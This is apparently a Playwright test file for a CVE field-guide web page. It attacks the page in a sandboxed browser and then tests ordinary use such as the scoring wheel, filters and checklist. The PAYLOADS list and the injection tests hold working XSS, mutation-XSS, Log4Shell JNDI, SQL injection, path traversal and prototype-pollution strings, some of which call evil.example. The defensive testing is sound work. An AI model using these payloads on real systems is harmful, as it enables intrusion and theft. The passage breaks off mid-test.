// Opens the finished page in a real browser, attacks it, and then uses it as a visitor would.
//
//   npm install --no-save playwright && npx playwright install chromium   (once)
//   cd website && node --test
//
// The page is served from a made-up address. Any request it sends anywhere else is caught
// and counts as a failure. Nothing here reaches the internet.
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { createRequire } from 'node:module';
import { join } from 'node:path';
import { after, before, describe, test } from 'node:test';
import { OUTPUT, SOURCE } from '../build.mjs';
import { safeLink } from '../src/guard.js';

const HOME = 'https://guide.example/';
const html = readFileSync(OUTPUT, 'utf8');
const { cves, catalog } = JSON.parse(readFileSync(join(SOURCE, 'cves.json'), 'utf8'));

let chromium;
try {
  ({ chromium } = createRequire(import.meta.url)('playwright'));
} catch {
  // Reported below as a skipped test, with the reason.
}

// Every payload sets window.breached if it ever runs, or asks for a file from evil.example.
const PAYLOADS = [
  '<script>window.breached=1</script>',
  '<img src=x onerror=window.breached=1>',
  '<img src=https://evil.example/pixel>',
  '<svg onload=window.breached=1>',
  '<svg><script>window.breached=1</script></svg>',
  '<svg><animate onbegin=window.breached=1 attributeName=x dur=1s>',
  '<details open ontoggle=window.breached=1><summary>x</summary></details>',
  '<iframe srcdoc="<script>parent.breached=1</script>"></iframe>',
  '<iframe src="javascript:parent.breached=1"></iframe>',
  '<a href="javascript:window.breached=1" id=x>click</a>',
  '<input autofocus onfocus=window.breached=1>',
  '<video><source onerror=window.breached=1></video>',
  '<math><mtext></form><form><mglyph><style></math><img src onerror=window.breached=1>',
  '<option><style></option></select><img src=x onerror=window.breached=1></style>', // CVE-2020-11023
  '<noscript><p title="</noscript><img src=x onerror=window.breached=1>">',
  '"><img src=x onerror=window.breached=1>',
  "' onmouseover='window.breached=1",
  '</textarea><script>window.breached=1</script>',
  '</script><script>window.breached=1</script>',
  '--><script>window.breached=1</script><!--',
  '<base href="https://evil.example/">',
  '<link rel=stylesheet href=https://evil.example/x.css>',
  '<meta http-equiv=refresh content="0;url=https://evil.example/">',
  '<form action=https://evil.example/><button>x</button></form>',
  'javascript:window.breached=1',
  '${window.breached=1}',
  '{{constructor.constructor("window.breached=1")()}}',
  '${jndi:ldap://evil.example/a}', // CVE-2021-44228
  "'; DROP TABLE flaws; --", // CVE-2023-34362
  '../../../../etc/passwd', // CVE-2021-41773
  '__proto__',
  'constructor',
  '{"__proto__":{"breached":1},"constructor":{"prototype":{"breached":1}}}',
  '{"cve":"<img src=x onerror=window.breached=1>","done":["<b>"],"query":{"toString":"x"},"sort":"constructor"}',
  '\u202e\u2066gnp.exe\u2069',
];

// The page as it would be with no content policy at all, to prove that the attacks are real.
const defenseless = html.replace(/(Content-Security-Policy" content=")[^"]+/, "$1default-src * data: 'unsafe-inline' 'unsafe-eval'");

const MARKUP = 'script, img, picture, iframe, object, embed, base, form, link, video, audio, math, a[href^="javascript" i], meta[http-equiv="refresh" i]';
// All that the page itself has of these: seven pictures and one script
const OWN = 'img img img img img img img script';

if (!chromium) test('everything in a real browser', { skip: 'Playwright is not installed. See the top of this file.' });

describe('the finished page', { skip: !chromium, concurrency: 6 }, () => {
  let browser;
  before(async () => { browser = await chromium.launch(); });
  after(() => browser?.close());

  // Opens the page and records everything it should never do.
  async function open({ body = html, headers = {}, hash = '', before: prepare, ...options } = {}) {
    const context = await browser.newContext({ viewport: { width: 1200, height: 800 }, reducedMotion: 'reduce', ...options });
    const page = await context.newPage();
    page.setDefaultTimeout(5000);
    const bad = [];
    page.on('pageerror', (error) => bad.push(`error: ${error.message}`));
    page.on('dialog', (dialog) => { bad.push(`dialog: ${dialog.message()}`); dialog.dismiss(); });
    page.on('popup', () => bad.push('popup'));
    page.on('download', () => bad.push('download'));
    await context.route('**/*', (route) => {
      const url = route.request().url();
      if (url.split('#')[0] === HOME) return route.fulfill({ contentType: 'text/html; charset=utf-8', headers, body });
      bad.push(`request: ${url}`);
      return route.abort();
    });
    if (prepare) await page.addInitScript(prepare.run, prepare.input);
    await page.goto(HOME + hash);
    return { page, bad, close: () => context.close() };
  }

  const finished = (page) => page.waitForFunction(() => document.getElementById('stopped').textContent !== 'Testing');
  const input = (page, id, text) =>
    page.evaluate(([name, value]) => {
      const box = document.getElementById(name);
      box.value = value;
      box.dispatchEvent(new Event('input', { bubbles: true }));
    }, [id, text]);

  // What the page looks like to an attacker who hopes something slipped in.
  const inspect = (page) =>
    page.evaluate((markup) => ({
      breached: window.breached ?? {}.breached ?? null,
      markup: [...document.querySelectorAll(markup)].map((node) => node.localName).sort().join(' '),
      stored: [...document.images].every((image) => image.getAttribute('src').startsWith('data:image/webp;base64,')),
      handlers: [...document.querySelectorAll('*')].filter((node) => node.getAttributeNames().some((name) => name.startsWith('on'))).length,
      links: [...document.querySelectorAll('a')].map((link) => link.getAttribute('href')),
    }), MARKUP);

  async function assertClean(page, bad, label) {
    const seen = await inspect(page);
    assert.equal(seen.breached, null, `${label}: code ran`);
    assert.equal(seen.markup, OWN, `${label}: nothing but the page's own pictures and script`);
    assert.ok(seen.stored, `${label}: every picture is stored in the page`);
    assert.equal(seen.handlers, 0, `${label}: no inline handlers`);
    for (const href of seen.links) assert.ok(href.startsWith('#') || safeLink(href) === href, `${label}: ${href}`);
    assert.deepEqual(bad, [], label);
  }

  test('loads alone, throws nothing and stops all ten attacks', async () => {
    const { page, bad, close } = await open();
    await finished(page);
    assert.equal(await page.textContent('#stopped'), '10 of 10 stopped');
    assert.equal(await page.locator('.verdict', { hasText: /^Stopped\./ }).count(), 10);
    await page.click('#again');
    await page.waitForFunction(() => !document.getElementById('again').disabled);
    assert.equal(await page.textContent('#stopped'), '10 of 10 stopped');
    await assertClean(page, bad, 'after the ten attacks');
    await close();
  });

  test('the page admits it when an attack works', async () => {
    // A policy that only reports blocks nothing, so it must not count as protection.
    const reportOnly = { 'content-security-policy-report-only': "default-src 'none'; script-src 'none'" };
    for (const headers of [{}, reportOnly]) {
      const { page, bad, close } = await open({ body: defenseless, headers });
      await finished(page);
      assert.equal(await page.textContent('#stopped'), '6 of 10 stopped');
      const failed = await page.evaluate(() => [...document.querySelectorAll('#attacks > li')].filter((row) => row.querySelector('.verdict').textContent.startsWith('Not confirmed')).map((row) => row.id));
      assert.deepEqual(failed, ['attack-raw-html', 'attack-run-text', 'attack-outside-script', 'attack-exfiltrate']);
      assert.ok(bad.some((line) => line.startsWith('request: https://image.example')), 'without the policy, the request really leaves');
      await close();
    }
  });

  test('the page does not list rules that the browser ignores', async () => {
    // Anything visible in front of the policy ends <head> early, and browsers obey the policy only there.
    const { page, close } = await open({ body: html.replace('<meta charset', () => 'x<meta charset') });
    await finished(page);
    assert.equal(await page.textContent('#stopped'), '6 of 10 stopped');
    assert.equal(await page.locator('#policy dt').count(), 0);
    assert.match(await page.textContent('#secured'), /None are active on this copy of the page/);
    assert.match(await page.textContent('#attack-run-text .code code'), /^script-src: not active$/);
    await close();
  });

  test('the header recommended in the README stops framing and downloads, and breaks nothing', async () => {
    const [, value] = readFileSync(join(SOURCE, '../README.md'), 'utf8').match(/^Content-Security-Policy: (.+)$/m);
    const recommended = { 'content-security-policy': value };

    // Injected HTML that saves a file on the visitor's device without a click.
    const body = html.replace('<main>', () => '<main><meta http-equiv="refresh" content="0;url=data:application/zip;base64,QQ==">');
    const attack = async (headers) => {
      const { page, bad, close } = await open({ body, headers });
      for (let i = 0; i < 20 && bad.length === 0; i++) await page.waitForTimeout(100);
      await close();
      return bad;
    };
    const [without, protectedPage] = await Promise.all([attack({}), attack(recommended)]);
    assert.deepEqual(without, ['download'], 'without the header, the attack works');
    assert.deepEqual(protectedPage, []);

    for (const headers of [{}, recommended]) {
      const { page, bad, close } = await open({ headers });
      await finished(page);
      assert.equal(await page.textContent('#stopped'), '10 of 10 stopped');
      await page.check('#do-update');
      await page.reload();
      assert.ok(await page.isChecked('#do-update'), 'ticks are still saved');
      await page.context().route('https://frame.example/', (route) => route.fulfill({ contentType: 'text/html', body: `<iframe src="${HOME}"></iframe>` }));
      await page.goto('https://frame.example/');
      assert.equal(await page.frameLocator('iframe').locator('h1').count(), headers === recommended ? 0 : 1, 'shown inside another site');
      assert.deepEqual(bad, []);
      await close();
    }
  });

  test('the page admits it when a defense in its own code is gone', async () => {
    const broken = [
      ['node.append(...children.flat());', "if (String(children[0]).startsWith('<img')) node.append(document.createElement('b')); node.append(...children.flat());"],
      ['  const clean = Object.create(null);', '  if (input?.constructor?.prototype?.admin) return { ...input };\n  const clean = Object.create(null);'],
      ['return /^CVE-', "if (text === 'constructor') return cves[0];\n    return /^CVE-"],
      ['HOSTS.has(url.hostname)', 'true'],
      ['const wanted = simple(', 'for (const end = performance.now() + (text.length > 80 ? 60 : 0); performance.now() < end;);\n    const wanted = simple('],
      ['if (!HIDDEN.test(piece))', 'if (true)'],
    ];
    let body = defenseless;
    for (const [from, to] of broken) {
      assert.equal(body.split(from).length, 2, from);
      body = body.replace(from, () => to);
    }
    const { page, close } = await open({ body });
    await finished(page);
    const claimed = await page.evaluate(() => [...document.querySelectorAll('#attacks > li')].filter((row) => row.querySelector('.verdict').textContent.startsWith('Stopped')).map((row) => row.id));
    assert.deepEqual(claimed, [], 'nothing was stopped, so nothing may be called stopped');
    assert.equal(await page.textContent('#stopped'), '0 of 10 stopped');
    await close();
  });

  test('every attack shows the defense that stopped it, and every rule is explained', async () => {
    const { page, close } = await open();
    const shown = await page.evaluate(() => Object.fromEntries([...document.querySelectorAll('#attacks > li')].map((row) => [row.id.slice(7), row.querySelector('.code code').textContent])));
    const wanted = {
      text: ['function el(', 'function fill('], 'raw-html': ["require-trusted-types-for 'script'", "trusted-types 'none'"], 'run-text': ["script-src 'self' 'sha256-"],
      'outside-script': ["script-src 'self' 'sha256-"], exfiltrate: ["connect-src 'none'", 'img-src data:'], poison: ['function readSaved('],
      builtin: ['function makeLibrary('], 'bad-link': ['function safeLink('], freeze: ['function clip('], 'hidden-text': ['function reveal('],
    };
    assert.deepEqual(Object.keys(shown), Object.keys(wanted));
    for (const [id, parts] of Object.entries(wanted)) for (const part of parts) assert.ok(shown[id].includes(part), `${id}: ${part}`);
    const rules = await page.evaluate(() => [...document.querySelectorAll('#policy dt')].map((rule) => [rule.textContent, rule.nextElementSibling.textContent]));
    assert.equal(rules.map(([rule]) => rule).join('; '), html.match(/Content-Security-Policy" content="([^"]+)"/)[1]);
    for (const [rule, meaning] of rules) assert.ok(meaning.length > 10, rule);
    await close();
  });

  test('a browser without Trusted Types is still protected by the rest of the policy', async () => {
    const body = html.replace("; require-trusted-types-for 'script'; trusted-types 'none'", '');
    assert.notEqual(body, html);
    // The page explains a policy line that is now missing, so take the text from the full one.
    const { page, bad, close } = await open({ body });
    await finished(page);
    assert.equal(await page.textContent('#stopped'), '10 of 10 stopped');
    assert.match(await page.textContent('#attack-raw-html .verdict'), /kept its script from running/);
    assert.equal((await inspect(page)).breached, null);
    assert.deepEqual(bad, []);
    await close();
  });

  test('every payload typed into every box stays text', async () => {
    const { page, bad, close } = await open();
    await finished(page);
    for (const payload of PAYLOADS) {
      for (const box of ['query', 'vector', 'draft']) await input(page, box, payload);
      await assertClean(page, bad, payload);
      const shown = await page.evaluate(() => [...document.querySelector('.echo').childNodes].filter((node) => node.nodeType === 3).map((node) => node.data).join(''));
      assert.equal(shown, payload.replace(/[\u202e\u2066\u2069]/g, ''), 'shown exactly as typed');
    }
    await close();
  });

  test('payloads in the address bar do nothing', async () => {
    const { page, bad, close } = await open();
    await finished(page);
    const openRows = () => page.evaluate(() => [...document.querySelectorAll('.flaw[open]')].map((row) => row.id));
    const atStart = await openRows();
    for (const payload of PAYLOADS) {
      await page.evaluate((text) => { location.hash = text; }, payload);
      await assertClean(page, bad, payload);
    }
    assert.deepEqual(await openRows(), atStart);
    await page.evaluate(() => { location.hash = 'cve-2014-0160'; });
    await page.waitForFunction(() => document.getElementById('cve-2014-0160').open);
    await close();
  });

  test('payloads in saved data are dropped (CVE-2019-10744)', async () => {
    const saved = [
      ...PAYLOADS,
      'null', '5', '"text"', '[]', '{"done":"do-update"}', '{"done":[null,5,{},["do-update"]]}',
      `{"done":${JSON.stringify(Array(200000).fill('do-update'))}}`,
    ];
    const { page, bad, close } = await open();
    for (const text of saved) {
      await page.evaluate((value) => localStorage.setItem('cve-field-guide', value), text);
      await page.reload();
      await finished(page);
      await assertClean(page, bad, text.slice(0, 80));
      assert.equal(await page.locator('#query').inputValue(), '', 'only the checklist is read back');
    }
    await page.evaluate(() => localStorage.setItem('cve-field-guide', '{"done":["do-update","constructor","<b>","do-update"],"query":"x"}'));
    await page.reload();
    assert.deepEqual(await page.evaluate(() => [...document.querySelectorAll('#protect :checked')].map((box) => box.id)), ['do-update']);
    assert.match(await page.textContent('#progress'), /^1 of 23 done/);
    await close();
  });

  test('a link that was cut short is not called safe', async () => {
    const { page, bad, close } = await open();
    const answer = async (text) => {
      await input(page, 'draft', text);
      return page.locator('#tried dd').nth(1).textContent();
    };
    assert.match(await answer('https://www.cve.org/CVERecord?id=CVE-2021-44228'), /^Allowed/);
    assert.match(await answer('https://evil.example/'), /^Refused/);
    assert.match(await answer(`https://www.cve.org${'\ufe00'.repeat(381)}.evil.example/login`), /^Not checked/);
    assert.deepEqual(bad, []);
    await close();
  });

  test('going back or using a second tab loses no tick and shows no old choice', async () => {
    const { page, bad, close } = await open();
    const ticked = () => page.evaluate(() => [...document.querySelectorAll('#protect :checked')].map((box) => box.id));
    await page.selectOption('#show', 'ransomware');
    await page.check('#do-update');
    const second = await page.context().newPage();
    await second.goto(HOME);
    await page.check('#do-manager');
    await second.check('#do-long');
    await second.uncheck('#do-update');
    await page.goto('about:blank');
    await page.goBack();
    await finished(page);
    assert.deepEqual(await ticked(), ['do-manager', 'do-long']);
    assert.equal(await page.locator('#show').inputValue(), 'all');
    assert.equal(await page.locator('.flaw').count(), 33);
    assert.deepEqual(bad, []);
    await close();
  });

  test('payloads handed over by a previous version of the page are checked too', async () => {
    const run = (saved) => {
      window.claude = { hot: { snapshot: (get) => { window.takeSnapshot = get; }, ready: (use) => use(JSON.parse(saved)) } };
    };
    const hostile = JSON.stringify({
      pick: '__proto__', suit: 'toString', cve: 'constructor', vector: 'CVSS:3.1/AV:X', query: '<img src=x onerror=window.breached=1>', show: '__proto__', sort: 'toString',
      draft: { toString: 'x' }, done: ['do-long', '<script>'], extra: 1,
    });
    const { page, bad, close } = await open({ before: { run, input: hostile } });
    await finished(page);
    await assertClean(page, bad, 'hostile state');
    const kept = await page.evaluate(() => window.takeSnapshot());
    assert.deepEqual([kept.pick, kept.cve], ['CVE-2021-44228', 'CVE-2021-44228']);
    assert.deepEqual([kept.suit, kept.show], ['all', 'all']);
    assert.equal(kept.sort, 'new');
    assert.deepEqual(kept.done, ['do-long']);
    assert.equal('extra' in kept, false);
    await close();

    // The first flaw in the list was scored with CVSS 4.0, so it is not on the scale.
    const long = JSON.stringify({ cve: cves[0].id, draft: 'a'.repeat(9999), query: 'a'.repeat(9999) });
    const cut = await open({ before: { run, input: long } });
    const { cve, draft, query } = await cut.page.evaluate(() => window.takeSnapshot());
    assert.deepEqual([cve, draft.length, query.length], ['CVE-2021-44228', 400, 80]);
    assert.deepEqual(cut.bad, []);
    await cut.close();

    // The first version of the page had no wheel, so it hands over a flaw but no number.
    const { pick, suit, ...earlier } = kept;
    for (const extra of [{}, { pick, suit: 'collars' }, { pick: 'zero' }]) {
      const good = { ...earlier, cve: 'CVE-2014-0160', vector: 'CVSS:3.1/AV:P/AC:H/PR:H/UI:R/S:U/C:L/I:N/A:N', query: 'memory', sort: 'score', ...extra };
      const second = await open({ before: { run, input: JSON.stringify(good) } });
      assert.equal(await second.page.locator('#numbers :checked').inputValue(), extra.pick ?? 'CVE-2014-0160');
      assert.equal(await second.page.locator('#suits :checked').inputValue(), extra.suit ?? 'all');
      assert.equal(await second.page.textContent('#score'), '1.6');
      assert.match(await second.page.textContent('#origin'), /The real flaw, Heartbleed, scores 7\.5, high\.$/);
      assert.equal(await second.page.locator('#query').inputValue(), 'memory');
      await second.page.click('#reset');
      assert.match(await second.page.textContent('#origin'), /the answers for Heartbleed\.$/);
      assert.deepEqual(second.bad, []);
      await second.close();
    }
  });

  test('HTML slipped into the page before it reaches you cannot run or load anything', async () => {
    // Meta refresh is left out on purpose: no content policy can stop it. The page says so.
    const injected = PAYLOADS.filter((payload) => payload.startsWith('<') && !payload.includes('refresh')).join('\n');
    const loads = '<script src="https://evil.example/x.js"></script><script type=module>window.breached=1</script><object data="https://evil.example/x"></object><embed src="https://evil.example/x"><style>@import "https://evil.example/x.css"; body { background: url(https://evil.example/x) }</style><p style="background:url(https://evil.example/x)">x</p>';
    const inject = (body, spot) => body.replace(spot, () => `${loads}${injected}</math></svg></noscript></select></style>${spot}`);

    const control = await open({ body: inject(defenseless, '<main>') });
    await control.page.waitForFunction(() => window.breached);
    assert.ok(control.bad.some((line) => line.includes('evil.example')), 'without the policy, the same HTML runs and loads files');
    await control.close();

    for (const spot of ['<main>', '</main>']) {
      const { page, bad, close } = await open({ body: inject(html, spot) });
      await page.waitForTimeout(300);
      assert.equal(await page.evaluate(() => window.breached ?? null), null);
      assert.equal(await page.evaluate(() => document.baseURI), HOME, 'an injected base tag is ignored');
      assert.deepEqual(bad.filter((line) => line.startsWith('request') || line.startsWith('dialog')), []);
      await close();
    }
  });

  test('a script or style with one changed character does not run', async () => {
    const script = await open({ body: html.replace("'use strict';", "'use strict' ;") });
    await script.page.waitForTimeout(300);
    assert.equal(await script.page.textContent('#stopped'), 'Testing');
    assert.equal(await script.page.locator('#flaws *').count(), 0);
    await script.close();
    // The page has two style sheets, one for the rooms and one with the pictures on their walls.
    const look = async (from, to) => {
      assert.equal(html.split(from).length, 2, from);
      const { page, close } = await open({ body: html.replace(from, () => to) });
      const seen = await page.evaluate(() => [getComputedStyle(document.body).marginTop, getComputedStyle(document.getElementById('hacked')).backgroundImage.slice(0, 9)]);
      await close();
      return seen;
    };
    assert.deepEqual(await look('--night: #17110b', '--night: #17110b'), ['0px', 'url("data']);
    assert.deepEqual(await look('--night: #17110b', '--night: #17110c'), ['8px', 'url("data'], 'browser default, so the rooms have no style');
    assert.deepEqual(await look('.white { background-image:', '.white {  background-image:'), ['0px', 'none'], 'no pictures on the walls');
  });

  test('five million characters in each box do not freeze the page (CVE-2022-25883)', async () => {
    const { page, bad, close } = await open();
    await finished(page);
    const slowest = await page.evaluate(() => {
      const huge = '<'.repeat(5_000_000);
      return Math.max(...['query', 'vector', 'draft'].map((id) => {
        const box = document.getElementById(id);
        box.value = huge;
        const start = performance.now();
        box.dispatchEvent(new Event('input', { bubbles: true }));
        return performance.now() - start;
      }));
    });
    assert.ok(slowest < 500, `${Math.round(slowest)} ms`);
    assert.equal(await page.locator('#query').inputValue().then((text) => text.length), 80);
    assert.equal(await page.locator('#draft').inputValue().then((text) => text.length), 400);
    assert.deepEqual(bad, []);
    await close();
  });

  // --- Everyday use ---------------------------------------------------------------

  test('the table, the score, the search and the checklist work', async () => {
    const { page, bad, close } = await open();
    const bet = (value) => page.check(`#numbers input[value="${value}"]`);
    await bet('CVE-2014-0160');
    assert.equal(await page.textContent('#flawName'), 'Heartbleed');
    assert.equal(await page.textContent('#score'), '7.5');
    await bet('CVE-2021-44228');
    await page.check('input[name=C][value=N]');
    await page.check('input[name=I][value=N]');
    await page.check('input[name=A][value=N]');
    assert.equal(await page.textContent('#score'), '0.0');
    assert.match(await page.textContent('#origin'), /You changed the answers\. The real flaw, Log4Shell, scores 10\.0, critical\./);
    await page.click('#reset');
    assert.equal(await page.textContent('#score'), '10.0');
    assert.equal(await page.textContent('#origin'), 'These are the answers for Log4Shell.');
    await page.fill('#vector', 'CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N');
    assert.equal(await page.textContent('#score'), '6.1');
    await page.fill('#vector', 'nonsense');
    assert.match(await page.textContent('#vectorNote'), /Not a complete/);
    await page.click('#reset');

    // Zero and the flaws scored with CVSS 4.0 have no answers of this kind, and the page says so.
    for (const [value, points, reason] of [['zero', '0', /^Nobody can answer .* for Log4Shell\.$/], ['CVE-2026-140097', '9.1', /^Vite was scored with the newer CVSS 4\.0, .* for Log4Shell\.$/]]) {
      await bet(value);
      assert.equal(await page.textContent('#points'), points);
      assert.equal(await page.textContent('#score'), '10.0');
      assert.match(await page.textContent('#origin'), reason);
    }

    await page.fill('#query', 'ransomware nobody would write this');
    assert.ok(await page.locator('#none').isVisible());
    await page.click('#clear');
    await page.selectOption('#show', 'ransomware');
    assert.equal(await page.textContent('#found'), `${await page.locator('.flaw').count()} flaws`);
    await page.selectOption('#sort', 'score');
    assert.equal(await page.locator('.flaw .points').first().textContent(), '10.0 Critical');
    await page.goto(`${HOME}#cve-2024-3094`);
    await page.waitForFunction(() => document.getElementById('cve-2024-3094')?.open);

    await page.check('#do-backup');
    assert.match(await page.textContent('#progress'), /^1 of 23 done/);
    await page.reload();
    assert.ok(await page.isChecked('#do-backup'));
    assert.deepEqual(bad, []);
    await close();
  });

  // What lies where on the gaming table, measured on the screen
  const table = (page) =>
    page.evaluate(() => {
      const at = (node) => { const box = node.getBoundingClientRect(); return { x: box.x + box.width / 2, y: box.y + box.height / 2, left: box.x, width: box.width }; };
      const [ball, wheel, scale, marker] = ['#ball', '#wheel', '.scale', '#marker'].map((selector) => at(document.querySelector(selector)));
      const away = (pocket) => Math.hypot(at(pocket).x - ball.x, at(pocket).y - ball.y);
      const pocket = [...document.querySelectorAll('#ring g')].sort((a, b) => away(a) - away(b))[0];
      const label = document.querySelector('#numbers :checked').closest('label');
      return {
        pocket: `${pocket.getAttribute('class')} ${pocket.textContent}`,
        bet: `${label.getAttribute('class')} ${label.querySelector('strong').textContent}`,
        top: Math.abs(ball.x - wheel.x) < 1 && ball.y < wheel.y,
        out: Math.round((Math.hypot(ball.x - wheel.x, ball.y - wheel.y) / wheel.width) * 1000) / 1000, // how far from the middle
        points: document.getElementById('points').textContent,
        name: document.getElementById('flawName').textContent,
        score: Number(document.getElementById('score').textContent),
        marker: ((marker.left - scale.left) / scale.width) * 10,
        call: document.getElementById('call').textContent,
        link: document.getElementById('flawLink').getAttribute('href'),
      };
    });

  test('every number on the table: the flaw, the wheel, the ball and the marker', async () => {
    const { page, bad, close } = await open();
    const ranked = [...cves].sort((a, b) => b.score - a.score || a.date.localeCompare(b.date));
    assert.equal(await page.locator('#numbers input').count(), cves.length + 1);
    assert.equal(await page.locator('#ring g').count(), cves.length + 1);
    for (const [i, cve] of [null, ...ranked].entries()) {
      await page.check(`#numbers input[value="${cve?.id ?? 'zero'}"]`);
      const seen = await table(page);
      const color = seen.bet.split(' ')[0];
      assert.deepEqual([seen.bet, seen.pocket, seen.top, seen.out], [`${color} ${i}`, `${color} ${i}`, true, 0.295], 'the ball lies in the same number, at the top');
      assert.equal(color === 'green', i === 0);
      assert.deepEqual([seen.name, seen.points, seen.link], cve ? [cve.name, cve.score.toFixed(1), `#${cve.id.toLowerCase()}`] : ['Zero-day', '0', '#protect']);
      if (cve?.version.startsWith('3')) assert.equal(seen.score, cve.score);
      assert.ok(Math.abs(seen.marker - seen.score) < 0.06, `the marker stands at ${seen.score}, not ${seen.marker}`);
      const words = cve ? `${i}, ${color === 'red' ? 'rouge' : 'noir'}, ${i % 2 ? 'impair' : 'pair'} et ${i <= 18 ? 'manque' : 'passe'}` : 'Z\u00e9ro';
      assert.equal(seen.call, words);
    }
    for (const key of ['C', 'I', 'A']) await page.check(`input[name=${key}][value=N]`);
    const none = await table(page);
    assert.ok(none.score === 0 && Math.abs(none.marker) < 0.06, 'the marker follows the answers');
    await page.focus('#numbers :checked');
    await page.keyboard.press('ArrowLeft');
    assert.equal((await table(page)).bet.split(' ')[1], String(cves.length - 1), 'the arrow keys move the bet');
    assert.deepEqual(bad, []);
    await close();
  });

  test('a spin ends on the number that was drawn, with or without motion', async () => {
    // These take the place of the random bytes, so that the test knows what has to come up.
    const run = (bytes) => {
      crypto.getRandomValues = (array) => array.fill(bytes.shift());
      document.addEventListener('transitionrun', ({ target }) => { if (target.id === 'head') window.turned = true; });
      // On a slow connection the wheel is on the screen before the script arrives.
      new MutationObserver((_, watcher) => {
        const wheel = document.getElementById('head');
        if (!wheel) return;
        wheel.getBoundingClientRect();
        watcher.disconnect();
      }).observe(document, { childList: true, subtree: true });
    };
    const pockets = cves.length + 1;
    const bytes = [255, 0, 5, pockets + 20, 250, 7, 9];
    const drawn = bytes.filter((byte) => byte < 256 - (256 % pockets)).map((byte) => byte % pockets);

    const still = await open({ before: { run, input: bytes } });
    const ring = await still.page.locator('#ring text').allTextContents();
    for (const pocket of drawn) {
      await still.page.click('#spin');
      const seen = await table(still.page);
      assert.deepEqual([seen.bet, seen.pocket.split(' ')[1]], [seen.pocket, ring[pocket]]);
      assert.equal(await still.page.evaluate(() => document.getAnimations().length), 0, 'nothing moves for people who asked for no motion');
    }
    assert.deepEqual(still.bad, []);
    await still.close();

    // With motion. The film of the spin is stopped at chosen moments, so that a slow computer sees the same.
    const { page, bad, close } = await open({ before: { run, input: bytes }, reducedMotion: 'no-preference' });
    const [FILM, LANDS] = [4600, 4600 * 0.72];
    const start = await table(page);
    assert.equal(start.pocket, start.bet);
    await page.evaluate(() => new Promise((resolve) => requestAnimationFrame(() => requestAnimationFrame(resolve))));
    assert.equal(await page.evaluate(() => window.turned), undefined, 'the wheel does not turn while the page loads');
    const shown = await page.evaluate(() => {
      document.getElementById('spin').click();
      for (const move of document.getAnimations()) move.pause();
      return [document.getElementById('call').textContent, document.getElementById('flawName').textContent];
    });
    assert.deepEqual(shown, ['Rien ne va plus', start.name], 'the result is not given away');
    const at = async (moment) => {
      await page.evaluate((time) => { for (const move of document.getAnimations()) move.currentTime = time; }, moment);
      return table(page);
    };
    const running = [await at(700), await at(1400)];
    assert.ok(running.every(({ out }) => out > 0.41) && running[0].pocket !== running[1].pocket, 'the ball runs round the rim');
    for (const moment of [LANDS + 1, 3700, 4200, FILM - 1]) {
      const seen = await at(moment);
      assert.deepEqual([seen.pocket.split(' ')[1], seen.out], [ring[drawn[0]], 0.295], `after ${moment} ms the ball lies in the number that was drawn`);
    }
    await page.evaluate(() => { for (const move of document.getAnimations()) move.finish(); });
    await page.waitForFunction(() => document.getElementById('call').textContent !== 'Rien ne va plus');
    const end = await table(page);
    assert.deepEqual([end.bet, end.pocket.split(' ')[1], end.top], [end.pocket, ring[drawn[0]], true]);

    // How long a spin takes, from the click until the number is called
    const spin = () => page.evaluate(() => new Promise((resolve) => {
      const call = document.getElementById('call');
      const clicked = performance.now();
      document.getElementById('spin').click();
      new MutationObserver((_, watcher) => {
        if (call.textContent === 'Rien ne va plus') return;
        watcher.disconnect();
        resolve(performance.now() - clicked);
      }).observe(call, { childList: true });
    }));
    const click = (...selectors) => page.evaluate((list) => { for (const selector of list) document.querySelector(selector).click(); }, selectors);
    await click('#spin', '#spin');
    assert.equal((await table(page)).bet.split(' ')[1], ring[drawn[1]], 'a second click shows the result at once');
    await click('#spin', '#numbers input[value="CVE-2014-0160"]');
    const chosen = await table(page);
    assert.deepEqual([chosen.name, chosen.call.split(',')[0]], ['Heartbleed', chosen.bet.split(' ')[1]], 'a bet placed during a spin ends it');
    const took = await spin();
    assert.ok(took > LANDS - 5, `the number is called when the ball lands, not after ${Math.round(took)} ms`);
    assert.equal((await table(page)).bet.split(' ')[1], ring[drawn[3]]);
    assert.deepEqual(bad, []);
    await close();
  });

  test('a tap on the score that sticks to the top changes nothing', async () => {
    const { page, close } = await open({ viewport: { width: 390, height: 844 }, hasTouch: true, isMobile: true });
    await page.check('input[name=A][value=L]');
    const before = await page.locator('#vector').inputValue();
    await page.evaluate(() => document.getElementById('reading').scrollIntoView({ block: 'center' }));
    const y = await page.evaluate(() => document.getElementById('rail').getBoundingClientRect().bottom - 30);
    assert.ok(y > 40 && y < 160, 'the score sticks to the top');
    for (const x of [60, 200, 300, 360]) await page.touchscreen.tap(x, y);
    await page.waitForTimeout(100);
    assert.equal(await page.locator('#vector').inputValue(), before);
    await close();
  });

  test('an incomplete vector can be copied as it is, or undone', async () => {
    const { page, close } = await open({ permissions: ['clipboard-read', 'clipboard-write'] });
    const start = await page.locator('#vector').inputValue();
    await page.click('#copyVector');
    assert.equal(await page.evaluate(() => navigator.clipboard.readText()), start);
    await page.fill('#vector', 'CVSS:3.1/AV:N');
    await page.click('#copyVector');
    assert.equal(await page.evaluate(() => navigator.clipboard.readText()), 'CVSS:3.1/AV:N');
    await page.click('#reset');
    assert.equal(await page.locator('#vector').inputValue(), start);
    assert.equal(await page.textContent('#vectorNote'), '');
    await close();
  });

  test('the filters, the order, the cards, the links and the chips match the data', async () => {
    const { page, close } = await open();
    const shown = () => page.evaluate(() => [...document.querySelectorAll('.flaw')].map((row) => row.id.toUpperCase()));
    const kinds = { all: () => true, exploited: (cve) => cve.exploited, ransomware: (cve) => cve.ransomware, page: (cve) => cve.attack };
    for (const [value, keep] of Object.entries(kinds)) {
      await page.selectOption('#show', value);
      assert.deepEqual((await shown()).sort(), cves.filter(keep).map((cve) => cve.id).sort(), value);
    }
    await page.selectOption('#show', 'all');
    for (const suit of ['horns', 'collars', 'nooses', 'tethers']) {
      await page.check(`#suits input[value=${suit}]`);
      assert.deepEqual((await shown()).sort(), cves.filter((cve) => cve.suit === suit).map((cve) => cve.id).sort(), suit);
    }
    await page.check('#suits input[value=all]');
    const cards = await page.evaluate(() => [...document.querySelectorAll('.flaw .face i')].map((card) => card.style.backgroundPosition));
    assert.equal(new Set(cards).size, cves.length, 'every flaw holds a card of its own');
    const orders = { new: (a, b) => b.date.localeCompare(a.date), old: (a, b) => a.date.localeCompare(b.date), score: (a, b) => b.score - a.score };
    for (const [value, order] of Object.entries(orders)) {
